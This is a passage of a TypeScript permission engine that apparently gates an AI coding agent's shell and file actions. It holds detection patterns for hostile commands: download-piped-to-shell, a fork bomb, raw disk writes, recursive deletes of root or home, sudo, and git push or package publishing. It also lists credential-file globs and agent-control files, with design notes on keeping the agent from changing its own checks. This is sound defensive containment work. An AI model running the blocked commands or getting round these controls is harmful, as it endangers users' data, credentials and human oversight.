/**
 * The permission engine: deterministic code that decides, never the model.
 *
 * EAG lessons encoded here:
 *  - S11/S12: safety rules cannot live in the prompt (compaction erases them);
 *    the thing that grants permission is never reachable by the thing permitted.
 *  - S17: the agent may change the code but never the judge (protected paths),
 *    it may change the repo but not publish it (git push needs a human).
 *  - S16/S12: every refusal is recorded (the agent emits a 'refusal' event).
 *
 * Decision order (as `check` runs it):
 *   hard denies (protected paths, workspace jail, shell write targets, the shell gate, plan mode)
 *   → user deny rules (a compound or redirected command matches when ANY of its parts matches)
 *   → user ask rules (same any-part match; N43: never settled by the auto-mode classifier)
 *   → ignore files (.tuglineignore / .gitignore reads)
 *   → credential stores (N36, every mode)
 *   → always-ask (dangerous commands, writes outside the workspace, agent-control files, screen capture)
 *   → secret files (lifted only by a rule that names the path, never by a wildcard)
 *   → user allow rules (EVERY segment of a compound command must match; then the credential/exfiltration floor
 *     in every mode, and the whole auto-mode floor in auto mode, still apply)
 *   → mode default.
 *
 * Honesty note (S8/S12): pattern checks on shell commands are a seatbelt, not a
 * sandbox. A determined attacker who controls the model can obfuscate commands.
 * The real boundaries are: ask mode for commands, the allowlist runner, and the
 * Docker sandbox (shell.sandbox = "docker").
 */
import { foreignWrite, type WorktreeIsolation } from '../sandbox/isolation.js';
import { readOnlyCommand } from '../approver/readonly.js';
import { credentialExfilHit, prefilter } from '../approver/prefilter.js';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import picomatch from 'picomatch';
import type { PermissionMode, ToolKind } from '../types.js';
import { ignoreIndexFor, type IgnoreIndex } from './ignore.js';
import { shellWriteTargets, UNKNOWN_CWD, unknownShown, type ShellWrite } from './shellWrites.js';
import { fingerprintProtected, firstGuardedUnder, protectedSet, readOnlyRootsInfo, TOO_MANY } from './protectFs.js';
import { isGitControlPath } from './nestedGit.js';
import { findDangerousAllowRules, isBroadProgram, isDangerousAllowRule } from '../approver/dangerousRules.js';
import { shellOps } from '../approver/shellOps.js';
import { selfModificationPath } from '../approver/selfmod.js';
import { gitSubcommandIndex, normalizeCommand, progName, resolveProgram } from '../approver/normalize.js';
import { parseGitGlobal } from '../approver/gitConfigKeys.js';
import { canonLongOptions, npmCommand, parseGitArgs } from '../approver/optionGrammar.js';
import { segmentMatcher } from './bashGlob.js';
import { DEFAULT_READ_ONLY_PATHS } from '../sandbox/settings.js';
import { PRIVILEGED_WRAPPERS, WRAPPER_NAMES, WRAPPERS } from '../approver/wrappers.js';

export type Decision = {
  decision: 'allow' | 'deny' | 'ask';
  reason: string;
  hard?: boolean;
  /** An 'ask' that no allow rule can lift (ask rules, dangerous commands, floors): the prompt must not offer "Always". */
  noAlways?: boolean;
};

/** N43: the reason prefix of an 'ask' that only exists because the mode is auto (the auto pipeline may settle it). */
export const AUTO_MODE_REASON = 'auto mode:';

export interface CheckInput {
  tool: string;
  kind: ToolKind;
  /** Absolute paths read or written */
  paths?: { path: string; write: boolean }[];
  /** Shell command line */
  command?: string;
  /** Directory the command runs in (default: the workspace); relative write targets resolve against it (R1). */
  cwd?: string;
  /** URL host for network tools */
  domain?: string;
  /** MCP server trusted flag */
  trusted?: boolean;
  /** Ask in every mode except yolo, regardless of kind (e.g. desktop screen capture) */
  forceAsk?: string;
}

export interface PolicyOptions {
  workspace: string;
  mode: PermissionMode;
  allow: string[];
  deny: string[];
  /** N43: rules that always ask a human, in every mode; in auto mode the classifier never settles them. */
  ask?: string[];
  /** N43 (`autoMode.classifyAllShell`): in auto mode no allow rule settles a shell command; the classifier sees every one. */
  autoClassifyAllShell?: boolean;
  protectedPaths: string[];
  additionalDirectories: string[];
  /** Directories readable without asking (skills, bundled assets) */
  readOnlyRoots?: string[];
  /**
   * WS12 (N9): when set, writes are limited to these workspace-relative globs
   * (e.g. the doc-sync agent: ["docs/**", "README.md"]). A hard deny: no rule
   * or mode lifts it.
   */
  writeOnly?: string[];
  /**
   * SPEC C5: what a read of a `.tuglineignore`-d path does: 'ask' (default,
   * in every mode, because the user hid it on purpose) or 'deny'.
   */
  ignoreMode?: 'ask' | 'deny';
  /** Reads of `.gitignore`-d paths: 'allow' (default) or 'ask'. */
  gitignoreReads?: 'allow' | 'ask';
  /** Hide `.gitignore`-d paths from glob/grep/list_dir too (default true). */
  hideGitignored?: boolean;
  /**
   * v1.2 N45 (review F1): the VS Code "Run read-only commands" auto-approve category. A shell command that would
   * ask only because of the mode runs when N43's read-only fast path (`approver/readonly.ts`, WS23's reader list
   * and rules) accepts it. Checked after every other rule, so secret files, reads outside the roots, dangerous
   * commands, agent-control writes and deny rules still decide first. Honoured from the user config only.
   */
  readOnlyCommands?: boolean;
  /**
   * N36 (first layer, before the OS sandbox): credential stores (absolute or ~/…; default sandbox.denyRead's list).
   * Reading one, through a file tool or a shell command that names it, asks in every mode, auto included.
   */
  credentialPaths?: string[];
  /** N36 review finding 1: default stores the user lets commands read (sandbox.allowRead, user scope). */
  credentialAllowRead?: string[];
  /**
   * v1.8 F024: the agent works in its own git worktree: a write into the main checkout or another agent's worktree
   * (file tool or a shell command's detected target) is a hard deny, whatever the mode, rules or extra directories.
   */
  isolation?: WorktreeIsolation;
  /**
   * v1.8 round 3 (the yolo sandbox rule): a description of the OS sandbox every command of this policy runs under when
   * it confines writes to the workspace (+ temp) with protected paths read-only (sandbox/index.ts writeConfinement),
   * else null. In yolo mode a write target that is only known at run time (and nothing else: not an unknown program,
   * not a rule match, not a known protected or outside target) is then allowed; without such a sandbox it asks.
   */
  writeConfinement?: () => string | null;
}

const CASE_INSENSITIVE_FS = process.platform === 'darwin' || process.platform === 'win32';

const SECRET_FILE = picomatch(['**/.env', '**/.env.*', '**/*.pem', '**/*.key', '**/*.p12', '**/*.pfx', '**/id_rsa*', '**/id_ed25519*', '**/id_ecdsa*', '**/.npmrc', '**/.pypirc', '**/.netrc', '**/credentials*', '**/.aws/**', '**/.ssh/**', '**/.gnupg/**', '**/.docker/config.json', '**/.kube/config'], { dot: true, nocase: true, ignore: ['**/.env.example', '**/.env.sample', '**/.env.template'] });

/**
 * T329: nested repositories (below the workspace root): the .git entry itself (a directory, or a gitfile that could
 * point at a planted git dir), its config, hooks and info/attributes run code when the user's git later runs there.
 * Also in the default protectedPaths (config.ts NESTED_GIT_PROTECTED), so file tools hard-deny them.
 */
export const NESTED_GIT_CONTROL = ['*/**/.git', '*/**/.git/config', '*/**/.git/config.worktree', '*/**/.git/hooks/**', '*/**/.git/info/attributes', '**/commondir'];

/**
 * Files that control the agent itself (its config, MCP servers, hooks, memory,
 * editor settings) or the CI. Writing them can plant persistent code execution
 * or loosen policy for the next session, so they ALWAYS ask — even in auto mode.
 */
export const AGENT_CONTROL_FILES = ['.mcp.json', '.vscode/**', '.tugline/**', '.claude/**', '.agents/**', '.cursor/**', 'AGENTS.md', 'CLAUDE.md', '**/AGENTS.md', '**/CLAUDE.md', '.github/**', '.gitlab-ci.yml', '.git/**', '.gitmodules', '.envrc', '.npmrc', '.pre-commit-config.yaml', '.husky/**', ...NESTED_GIT_CONTROL];
const AGENT_CONTROL = picomatch(AGENT_CONTROL_FILES, { dot: true, nocase: true });

// ------------------------------------------------------------ shell analysis

/** Split a command line into simple commands at ; && || | & and newlines (quote-aware). */
export function splitCommandSegments(cmd: string): string[] {
  const segs: string[] = [];
  let cur = '';
  let q: string | null = null;
  for (let i = 0; i < cmd.length; i++) {
    const c = cmd[i];
    if (q) {
      cur += c;
      if (c === q) q = null;
      else if (c === '\\' && q === '"' && i + 1 < cmd.length) cur += cmd[++i];
      continue;
    }
    if (c === "'" || c === '"') {
      q = c;
      cur += c;
      continue;
    }
    if (c === '\\' && i + 1 < cmd.length) {
      cur += c + cmd[++i];
      continue;
    }
    if (c === ';' || c === '\n' || c === '|' || c === '&') {
      if (cur.trim()) segs.push(cur.trim());
      cur = '';
      if ((c === '|' || c === '&') && cmd[i + 1] === c) i++;
      continue;
    }
    cur += c;
  }
  if (cur.trim()) segs.push(cur.trim());
  return segs;
}

/** Tokens of one simple command, quotes removed, leading env assignments and wrappers skipped. */
function tokens(seg: string): string[] {
  const out: string[] = [];
  const re = /"((?:[^"\\]|\\.)*)"|'([^']*)'|(\S+)/g;
  let m: RegExpExecArray | null;
  while ((m = re.exec(seg))) out.push(m[1] ?? m[2] ?? m[3]);
  while (out.length && /^[A-Za-z_][A-Za-z0-9_]*=/.test(out[0])) out.shift();
  // T340 round 3: wrappers (and their options) by the one wrapper table
  // (a runner with its subcommand, `uv run X`, is kept: suggestRule judges it as a runner)
  if (out.length && !WRAPPERS[progName(out[0]!)]?.sub) out.splice(0, resolveProgram(out));
  return out;
}

const SHELLS = /^(.*\/)?(?:(?:r?(?:ba|z|k)|da|fi|c|tc|mk|lk|ok|lok|po|a|y)?sh|bash\d[\d.]*)$/;
// F006 round 3: `${HOME:?}`, `${HOME:-/x}`, `${HOME}/*`, `$HOME/*` name the home directory too
const DANGEROUS_RM_TARGET = /^(\/|\/\*|~|~\/|~\/\*|\$HOME(?:\/\*?)?|\$\{HOME(?::?[-=?+][^}]*)?\}(?:\/\*?)?|\.\.?\/?|\.\.\/\.\.\/?|\*|\.\/\*|\/(etc|usr|bin|var|home|Users|System|opt)(\/.*)?)$/;

/**
 * T351 round 3: the global-option grammar of each package manager: options that take a value as the next word, and
 * flags. An option in neither list may be either (npm's nopt takes the next word as the value of an unknown option),
 * so both readings are followed.
 */
const PM_GRAMMAR: Record<string, { values: Set<string>; flags: Set<string> }> = {
  npm: {
    values: new Set(['--loglevel', '--prefix', '--registry', '--userconfig', '--globalconfig', '--cache', '--workspace', '-w', '--tag', '--access', '--otp', '--scope', '--auth-type', '--cafile', '--cert', '--key', '--proxy', '--https-proxy', '--noproxy', '--umask', '--fetch-retries', '--fetch-timeout', '--include', '--omit', '--install-strategy', '--script-shell', '--node-options', '--provenance-file', '--before', '--location']),
    flags: new Set(['--silent', '-s', '--quiet', '-q', '--global', '-g', '--dry-run', '--json', '--yes', '-y', '--force', '-f', '--verbose', '-d', '-dd', '-ddd', '--workspaces', '-ws', '--include-workspace-root', '--ignore-scripts', '--offline', '--prefer-offline', '--prefer-online', '--provenance', '--no-audit', '--no-fund', '--legacy-peer-deps', '--color', '--no-color', '--progress', '--no-progress', '--foreground-scripts', '-l', '--long', '-p', '--parseable']),
  },
  pnpm: {
    values: new Set(['-C', '--dir', '--filter', '-F', '--filter-prod', '--workspace-concurrency', '--reporter', '--loglevel', '--store-dir', '--virtual-store-dir', '--test-pattern', '--changed-files-ignore-pattern', '--tag', '--access', '--otp', '--registry', '--publish-branch', '--report-summary']),
    flags: new Set(['-w', '--workspace-root', '-r', '--recursive', '--silent', '-s', '--stream', '--parallel', '--aggregate-output', '-g', '--global', '--no-bail', '--json', '--dry-run', '--frozen-lockfile', '--offline', '--prefer-offline', '--color', '--no-color', '--force', '--no-git-checks', '--include-workspace-root', '--fail-if-no-match', '--sort', '--no-sort', '--reverse']),
  },
  yarn: {
    values: new Set(['--cwd', '--cache-folder', '--modules-folder', '--registry', '--mutex', '--network-timeout', '--link-folder', '--global-folder', '--use-yarnrc', '--otp', '--tag', '--access', '--new-version']),
    flags: new Set(['--silent', '-s', '--verbose', '--offline', '--prefer-offline', '--frozen-lockfile', '--json', '--non-interactive', '--no-progress', '--no-default-rc', '--emoji', '--no-emoji', '--production', '--prod', '--ignore-scripts', '--force', '--flat']),
  },
  bun: { values: new Set(['--cwd', '--config', '-c', '--registry', '--tag', '--access', '--otp', '--filter']), flags: new Set(['--silent', '--verbose', '--dry-run', '--frozen-lockfile', '--production', '-p', '-g', '--global', '--no-progress']) },
};

/** T351: every word a package manager may take as its subcommand after its global options (both readings of an unknown option). */
function packageSubcommands(t: string[]): Set<string> {
  const g = PM_GRAMMAR[path.basename(t[0]!)] ?? { values: new Set<string>(), flags: new Set<string>() };
  const out = new Set<string>();
  const walk = (k: number, budget: number): void => {
    for (; k < t.length; k++) {
      const a = t[k]!;
      // T351 (contain round): nopt ends the options at `--` and the next word is still the command (`npm -- publish`)
      if (a === '--') {
        const next = t[k + 1];
        if (next !== undefined) {
          out.add(next);
          const full = t[0] === 'npm' || /\/npm$/.test(t[0]!) ? npmCommand(next) : undefined;
          if (full) out.add(full);
        }
        return;
      }
      if (!a.startsWith('-') || a === '-') {
        out.add(a);
        // T351 final review: npm runs the command a unique abbreviation or alias names (`npm pub` is publish)
        const full = t[0] === 'npm' || /\/npm$/.test(t[0]!) ? npmCommand(a) : undefined;
        if (full) out.add(full);
        return;
      }
      if (a.includes('=') || g.flags.has(a) || /^--no-/.test(a)) continue;
      if (g.values.has(a)) {
        k++;
        continue;
      }
      // unknown: a flag, or an option with a value
      if (budget > 0) walk(k + 2, budget - 1);
    }
  };
  walk(1, 6);
  return out;
}

/** The package runners' verbs per package manager (npm's own abbreviations are resolved by npmCommand). */
const RUNNER_VERBS: Readonly<Record<string, readonly string[]>> = { npm: ['exec'], pnpm: ['dlx', 'exec'], yarn: ['dlx', 'exec'], bun: ['x', 'exec'] };

/** The package manager a runner's command word names (`npm@10`, `pnpm@latest`, `@yarnpkg/cli-dist@4`), else the word. */
function managerWord(w: string): string {
  if (/^@yarnpkg\/cli(?:-dist)?(?:@.*)?$/s.test(w)) return 'yarn';
  return w.replace(/^(npm|pnpm|yarn|bun)@.*$/s, '$1');
}

function shellWord(w: string): string {
  return /^[\w@%+=:,./-]+$/.test(w) ? w : `'${w.replace(/'/g, `'\\''`)}'`;
}

/**
 * T351 (confirming review): the reason the command a package runner would run needs a human, or null. Every
 * position where that command may start is checked (after `--`, and each word that is not an option: an unknown
 * option may take a value), so a runner can only be over-asked, never under-asked.
 */
function runnerReason(t: string[], prog: string, depth: number): string | null {
  let rest: string[] | undefined;
  if (/^(?:npx|pnpx|bunx)$/.test(prog)) rest = t.slice(1);
  else if (RUNNER_VERBS[prog]) {
    const subs = packageSubcommands([prog, ...t.slice(1)]);
    const at = t.findIndex((w, k) => k > 0 && subs.has(w) && RUNNER_VERBS[prog]!.includes(prog === 'npm' ? (npmCommand(w) ?? w) : w));
    if (at > 0) rest = t.slice(at + 1);
  }
  if (!rest) return null;
  const argvs: string[][] = [];
  const lines: string[] = [];
  for (let j = 0; j < rest.length; j++) {
    const w = rest[j]!;
    if (w === '--') {
      argvs.push(rest.slice(j + 1));
      break;
    }
    const call = /^(?:--call|-c)=(.*)$/s.exec(w);
    if (call) lines.push(call[1]!);
    else if (w === '--call' || /^-[A-Za-z]*c$/.test(w)) {
      if (rest[j + 1] !== undefined) lines.push(rest[++j]!);
    } else if (!w.startsWith('-')) {
      argvs.push(rest.slice(j));
      if (/\s/.test(w)) lines.push(w); // `yarn exec 'npm publish'`, `bun exec "npm publish"`: a shell line
    }
  }
  for (const a of argvs) {
    if (!a.length) continue;
    const r = dangerousReason([managerWord(a[0]!), ...a.slice(1)].map(shellWord).join(' '), depth + 1);
    if (r) return r;
  }
  for (const l of lines) {
    const r = dangerousReason(l, depth + 1);
    if (r) return r;
  }
  return null;
}

/** Why this command needs a human even in auto mode, or null. Tokenized, not a single regex. */
export function dangerousReason(command: string, depth = 0): string | null {
  const c = command.trim();
  if (/\$\(\s*(curl|wget)|<\(\s*(curl|wget)|`\s*(curl|wget)/.test(c)) return 'executes downloaded code';
  if (/:\(\)\s*\{\s*:\s*\|\s*:\s*&\s*\}\s*;\s*:/.test(c)) return 'fork bomb';
  if (/>\s*\/dev\/(sd|disk|nvme|hd)/.test(c)) return 'writes to a raw device';
  const segs = splitCommandSegments(c);
  // download piped into an interpreter: curl … | sh / python / node
  const raw = c.replace(/'[^']*'|"(?:[^"\\]|\\.)*"/g, '""');
  if (/(curl|wget)\b[^;&]*\|\s*(sudo\s+)?\S*(ba|z|da)?sh\b|(curl|wget)\b[^;&]*\|\s*\S*(python\d*|node|perl|ruby)\b/.test(raw)) return 'pipes a download into an interpreter';
  // round 5: the same checks on every simple command as the shell will run it (wrappers resolved, `function f {…}`,
  // `coproc`, …) and on the code it runs (`trap "…"`, `sh -c`, `$(…)`, `<(…)`, here-strings, git -c core.pager=…)
  const lists: string[][] = segs.map(tokens);
  let n: ReturnType<typeof normalizeCommand> | undefined;
  try {
    n = normalizeCommand(c);
  } catch {
    n = undefined;
  }
  // round 6: the same simple commands the deny matcher sees: canonical, as written, and with their wrappers, so
  // `function g { sudo ls; }`, `g() { sudo ls; }` and `coproc sudo ls` meet the privilege check like `sudo ls`
  if (n)
    for (const x of n.commands) {
      if (x.argv.length) lists.push(x.argv);
      if (x.rawArgv?.length) lists.push(x.rawArgv);
      const priv = (x.wrappers ?? []).find((w) => PRIVILEGED_WRAPPERS.has(w) || /^(?:su|runuser)$/.test(w));
      if (priv) return 'privilege escalation';
    }
  if (n && depth < 6)
    for (const inner of [...n.shell, ...n.subst, ...n.execs]) {
      const r = dangerousReason(inner, depth + 1);
      if (r) return r;
    }
  for (const t of lists) {
    if (!t.length) continue;
    // T351 (contain round): a package manager npx runs with a version (`npx -y npm@10 publish`) is that manager
    const prog = path.basename(t[0]).replace(/^(npm|pnpm|yarn|bun)@[^/]*$/, '$1');
    if (PRIVILEGED_WRAPPERS.has(prog) || /^(?:su|runuser)$/.test(prog)) return 'privilege escalation';
    // N36 review finding 17: trusting a workspace lets its project config change the harness (and, with
    // trustProjectConfig, loosen the sandbox): only the user decides that, never the model
    if (t.some((x, k) => x === 'trust-project' && t[k - 1] === 'sandbox') || (/^(tug|tugline|oh)$/.test(prog) && t.some((x) => x === '--trust' || x.startsWith('--trust=')))) return 'changes which workspaces the harness trusts';
    if (['mkfs', 'fdisk', 'shutdown', 'reboot', 'halt', 'poweroff'].some((p) => prog === p || prog.startsWith(p + '.'))) return 'system-level destructive command';
    if (prog === 'diskutil' && t.includes('erase')) return 'erases a disk';
    if (prog === 'dd' && t.some((x) => x.startsWith('of=/dev/'))) return 'raw disk write';
    if (SHELLS.test(prog) && t.some((x) => x === '-c') ) {
      const inner = t[t.indexOf('-c') + 1] ?? '';
      const r = dangerousReason(inner);
      if (r) return r;
    }
    if (prog === 'rm') {
      // (final review: `--rec` is --recursive, getopt_long)
      const flags = canonLongOptions('rm', t.slice(1)).words.filter((x) => x.startsWith('-'));
      const recursive = flags.some((f) => f === '--recursive' || (/^-[A-Za-z]+$/.test(f) && /[rR]/.test(f)));
      const targets = t.slice(1).filter((x) => !x.startsWith('-'));
      if (recursive && targets.some((x) => DANGEROUS_RM_TARGET.test(x))) return 'recursive delete of a root, system, home or parent directory';
    }
    if (prog === 'chmod' && canonLongOptions('chmod', t.slice(1)).words.some((x) => x === '-R' || x === '--recursive' || /^-[A-Za-z]*R/.test(x)) && t.some((x) => x === '/' || x === '~')) return 'recursive permission change on root/home';
    if (prog === 'git') {
      // T501: the subcommand after git's global options per git.c (parseGitGlobal: `--attr-source X`, `--config-env X`
      // take a value; an unknown option makes every later word a candidate), and its options by git's parse-options
      // grammar (optionGrammar.ts: `reset --har`, `clean -df`, `clean --for`, `branch --del --for`)
      for (const at of parseGitGlobal(t).subs) {
        const sub = t[at] ?? '';
        const rest = t.slice(at + 1);
        const p = parseGitArgs(sub, rest);
        const has = (...ids: string[]) => !!p?.options.some((o) => !o.negated && ids.includes(o.id));
        const ambiguous = (...ids: string[]) => !!p?.problems.some((x) => ids.some((id) => x.includes(`--${id}`)));
        if (sub === 'push') return 'publishes the change (the agent may change the repo, not publish it)';
        if (sub === 'reset' && (rest.includes('--hard') || has('hard') || ambiguous('hard'))) return 'discards uncommitted work';
        if (sub === 'clean' && (rest.some((x) => /^-[a-z]*f/.test(x) || x === '--force') || has('force') || ambiguous('force'))) return 'deletes untracked files';
        if ((sub === 'checkout' || sub === 'restore') && rest.some((x) => x === '.' || x === '--' && rest[rest.indexOf('--') + 1] === '.')) return 'discards uncommitted work';
        if (sub === 'branch' && (rest.some((x) => x === '-D') || has('-D') || (has('delete') && has('force')) || ambiguous('delete'))) return 'force-deletes a branch';
      }
    }
    // T351 (confirming review): a package runner runs another command, which is checked as if run directly:
    // `npm exec -- npm publish`, `npm x …`, `npx --yes npm@latest pub`, `pnpm dlx|exec`, `yarn dlx|exec`, `bunx`,
    // `bun x|exec`, and the shell line of `-c` / `--call` (`npm exec -c 'npm publish'`)
    if (depth < 6) {
      const r = runnerReason(t, prog, depth);
      if (r) return r;
    }
    // T351 (fuzz): after the package manager's global options (`npm --prefix . publish`, `pnpm -C pkg publish`)
    // (T351 confirming review: as the manager the word names, so `npx npm@latest pub` resolves npm's abbreviation too)
    if ((prog === 'npm' || prog === 'pnpm' || prog === 'yarn' || prog === 'bun') && packageSubcommands([prog, ...t.slice(1)]).has('publish')) return 'publishes a package';
    // (yarn 2+: `yarn npm publish`, `yarn workspace NAME npm publish`, `yarn workspaces foreach … npm publish`)
    if (prog === 'yarn' && t.some((x, k) => x === 'npm' && t.slice(k + 1).find((y) => !y.startsWith('-')) === 'publish')) return 'publishes a package';
    if ((prog === 'twine' && t[1] === 'upload') || (prog === 'cargo' && t[1] === 'publish') || (prog === 'docker' && t[1] === 'push') || (prog === 'gh' && ['release', 'pr', 'repo'].includes(t[1]) && ['create', 'merge', 'delete'].includes(t[2]))) return 'publishes or changes a remote';
  }
  return null;
}

// ------------------------------------------------------------ paths

/**
 * Resolve a path the way the OS will when writing it: symlinks are followed even
 * when the final link is dangling, so links cannot escape the workspace or reach
 * a protected file.
 */
export function realResolve(p: string, depth = 0): string {
  const abs = path.resolve(p);
  if (depth > 16) return abs;
  let st: fs.Stats | undefined;
  try {
    st = fs.lstatSync(abs);
  } catch {
    st = undefined;
  }
  if (st?.isSymbolicLink()) {
    let link: string;
    try {
      link = fs.readlinkSync(abs);
    } catch {
      return abs;
    }
    // Relative link targets are relative to the link's (real) directory.
    return realResolve(path.resolve(realResolve(path.dirname(abs), depth + 1), link), depth + 1);
  }
  if (st) {
    try {
      return fs.realpathSync(abs);
    } catch {
      return abs;
    }
  }
  const parent = path.dirname(abs);
  if (parent === abs) return abs;
  return path.join(realResolve(parent, depth + 1), path.basename(abs));
}

export function isInside(child: string, parent: string): boolean {
  const a = CASE_INSENSITIVE_FS ? child.toLowerCase() : child;
  const b = CASE_INSENSITIVE_FS ? parent.toLowerCase() : parent;
  const rel = path.relative(b, a);
  // a file named `..secret` is inside; only `..` and `../…` leave
  return rel === '' || (rel !== '..' && !rel.startsWith('..' + path.sep) && !path.isAbsolute(rel));
}

/** fnmatch(3) without FNM_PATHNAME / FNM_PERIOD, as find's -name / -path use it: `*` also matches `/` and a leading dot. */
function fnmatchRegex(pattern: string, nocase: boolean): RegExp {
  let re = '';
  for (let i = 0; i < pattern.length; i++) {
    const c = pattern[i]!;
    if (c === '\\' && i + 1 < pattern.length) re += pattern[++i]!.replace(/[.+?^${}()|[\]\\*]/g, '\\$&');
    else if (c === '*') re += '[\\s\\S]*';
    else if (c === '?') re += '[\\s\\S]';
    else if (c === '[') {
      const end = pattern.indexOf(']', i + 2);
      if (end < 0) re += '\\[';
      else {
        re += '[' + pattern.slice(i + 1, end).replace(/^!/, '^').replace(/\\/g, '\\\\') + ']';
        i = end;
      }
    } else re += c.replace(/[.+^${}()|\\]/g, '\\$&');
  }
  return new RegExp(`^${re}$`, nocase ? 'i' : '');
}

/** Does one find/fd test select a file with this basename and printed path? An unreadable pattern matches (fail closed). */
function findTestMatches(t: { kind: string; pattern: string; nocase: boolean }, name: string, shown: string): boolean {
  try {
    switch (t.kind) {
      case 'name':
        return fnmatchRegex(t.pattern, t.nocase).test(name);
      case 'path':
        return fnmatchRegex(t.pattern, t.nocase).test(shown);
      case 'regex':
        return new RegExp(`^(?:${t.pattern})$`, t.nocase ? 'i' : '').test(shown);
      case 'fdregex':
        return new RegExp(t.pattern, t.nocase ? 'i' : '').test(name);
      case 'fdglob':
        return picomatch(t.pattern, { dot: true, nocase: t.nocase })(name);
      case 'ext':
        return name.toLowerCase().endsWith(`.${t.pattern.toLowerCase()}`);
    }
  } catch {
    return true;
  }
  return true;
}

/** Match "tool" / "tool(spec)" rules. `*` is a wildcard in tool names and specs. */
function wildcard(pattern: string): RegExp {
  return new RegExp('^' + pattern.split('*').map((s) => s.replace(/[.+?^${}()|[\]\\]/g, '\\$&')).join('.*') + '$', 's');
}

/** Commands containing substitution or redirection are never auto-allowed by a prefix rule. */
const UNSAFE_FOR_RULES = /\$\(|`|<\(|>\(|>|<|\n/;

/**
 * A rule spec for shell commands as a regex. `*` is a wildcard; `prefix:*` is a prefix. T138: a prefix spec (`prefix:*`,
 * or `prefix*` where the prefix ends in a letter, digit or `_` and has no other `*`) matches the prefix as whole words:
 * the prefix itself or the prefix, a blank and more (`ls`, `ls -la`; `npm run lint`, `npm run lint --fix`), never a
 * longer word (`lsof`, `npm run lint-and-publish`, `git statusx`). `words` false gives the plain glob (a superset),
 * which deny and ask rules use so that they only ever match more.
 */
function commandSpecRegex(spec: string, words = true): RegExp {
  const colon = spec.endsWith(':*') ? spec.slice(0, -2) : undefined;
  const prefix = colon ?? (/^[^*]*[A-Za-z0-9_]\*$/s.test(spec) ? spec.slice(0, -1) : undefined);
  if (words && prefix !== undefined && !prefix.includes('*') && prefix.trim()) return new RegExp('^' + prefix.replace(/[.+?^${}()|[\]\\]/g, '\\$&') + '(?:\\s[\\s\\S]*)?$');
  return wildcard(colon !== undefined ? colon + '*' : spec);
}

/**
 * Every spelling of a command a deny or ask rule must be tried against: the whole line, each segment (`;` `&&` `||`
 * `|` `&` newline), each simple command with wrappers (`sudo`, `env`, `nice`, `timeout`, `xargs` …) and redirections
 * removed, `git` without its global options (`git -C . commit` → `git commit`), and the code inside `sh -c`, `eval`,
 * `$(…)`, backticks, `watch`, `find -exec` and `fd -x`, recursively. `opaque` is true when the line cannot be analysed
 * (a program name computed at run time, a nesting deeper than the cap, a lexer failure): a deny or ask rule then
 * counts as matching, because "I could not tell" must never read as "no match".
 */
function commandViews(cmd: string, depth = 0): { views: Set<string>; opaque: boolean } {
  const views = new Set<string>([cmd.trim()]);
  let opaque = false;
  for (const s of splitCommandSegments(cmd)) views.add(s);
  let n: ReturnType<typeof normalizeCommand>;
  try {
    n = normalizeCommand(cmd);
  } catch {
    return { views, opaque: true };
  }
  if (n.dynamic.length) opaque = true;
  for (const c of n.commands) {
    if (!c.argv.length) continue;
    views.add(c.argv.join(' '));
    // round 4: and as written (`-rf` not split), for rules spelled that way
    if (c.rawArgv?.length) views.add(c.rawArgv.join(' '));
    // T340 (fuzz): each wrapper with what follows it, so a rule on a wrapper (`bash(sudo *)`, `bash(timeout *)`) also
    // matches when the wrapper is not the first word: `env -i sudo rm x`, `X=1 sudo rm x`, `nice sudo rm x`
    const head = c.head ?? [];
    for (let k = 0; k < head.length; k++) {
      const w = progName(head[k]!);
      if (!c.wrappers?.includes(w)) continue;
      views.add([w, ...head.slice(k + 1), ...(c.rawArgv ?? c.argv)].join(' '));
      views.add([w, ...head.slice(k + 1), ...c.argv].join(' '));
    }
    // T134: `git -C . commit`, `git -c user.name=x commit` are `git commit` to a rule
    if (c.argv[0] === 'git') {
      const k = gitSubcommandIndex(c.argv.slice(1));
      if (k > 0) views.add(['git', ...c.argv.slice(1 + k)].join(' '));
    }
  }
  for (const form of [n.kept, n.resolved]) for (const s of splitCommandSegments(form)) views.add(s);
  // T094/T134: what find -exec / fd -x run, and watch's command (in n.shell), are commands of the line too
  const inner = [...n.shell, ...n.subst, ...n.execs];
  if (inner.length && depth >= 6) opaque = true;
  else
    for (const i of inner) {
      const r = commandViews(i, depth + 1);
      for (const v of r.views) views.add(v);
      opaque ||= r.opaque;
    }
  return { views, opaque };
}

/**
 * T094/T134 round 4: the programs of a line that get words only known at run time (xargs / parallel input, find -exec
 * and fd -x file names, an expansion as the first argument such as `git $(echo push)`), nested code included. A rule
 * whose program word is one of them matches: the rule needs a literal word the command only has at run time.
 */
function runtimePrograms(cmd: string, depth = 0, out = new Set<string>()): Set<string> {
  let n: ReturnType<typeof normalizeCommand>;
  try {
    n = normalizeCommand(cmd);
  } catch {
    return out;
  }
  for (const c of n.commands) if (c.runtimeArgs && c.argv[0]) out.add(c.argv[0]);
  for (const e of n.execs) {
    const p = e.trim().split(/\s+/)[0];
    if (p) out.add(progName(p.replace(/^"|"$/g, '')));
  }
  if (depth < 6) for (const inner of [...n.shell, ...n.subst, ...n.execs]) runtimePrograms(inner, depth + 1, out);
  return out;
}

/**
 * Does a rule match a call?
 *
 * `any` is for DENY and ASK rules, which must fire when ANY part of the call matches and when the call cannot be
 * analysed (fail closed): a shell command matches when any of its parts matches (`cd src && rm -rf build`,
 * `rm -rf build > /dev/null`, `(rm x)`, `$(rm x)`, `sh -c 'rm x'`), and a file call matches when any one of its
 * paths matches. Allow rules keep the strict form: EVERY segment must match and a command with redirection or
 * substitution never matches (`any` false).
 */
export function ruleMatches(rule: string, input: CheckInput, workspace: string, any = false): boolean {
  const m = rule.match(/^([\w*.-]+)(?:\((.*)\))?$/s);
  if (!m) return false;
  const [, toolPat, spec] = m;
  const kindAlias: Record<string, ToolKind> = { Read: 'read', Edit: 'edit', Write: 'edit', Bash: 'execute' };
  // N43 (capability from Qwen Code rule-parser TOOL_NAME_ALIASES): Claude-Code / Qwen tool names name our tools
  const nameAlias: Record<string, string[]> = { WebFetch: ['web_fetch'], WebSearch: ['web_search'], Grep: ['grep'], Glob: ['glob'], LS: ['list_dir'], ReadFile: ['read_file'], WriteFile: ['write_file'], Task: ['task'], 'Agent': ['task'], TodoWrite: ['todo_write'], NotebookEdit: ['notebook_edit'], MultiEdit: ['multi_edit'] };
  const toolOk = wildcard(toolPat).test(input.tool) || kindAlias[toolPat] === input.kind || toolPat === input.kind || (nameAlias[toolPat]?.includes(input.tool) ?? false);
  if (!toolOk) return false;
  if (spec === undefined || spec === '' || spec === '*') return true;
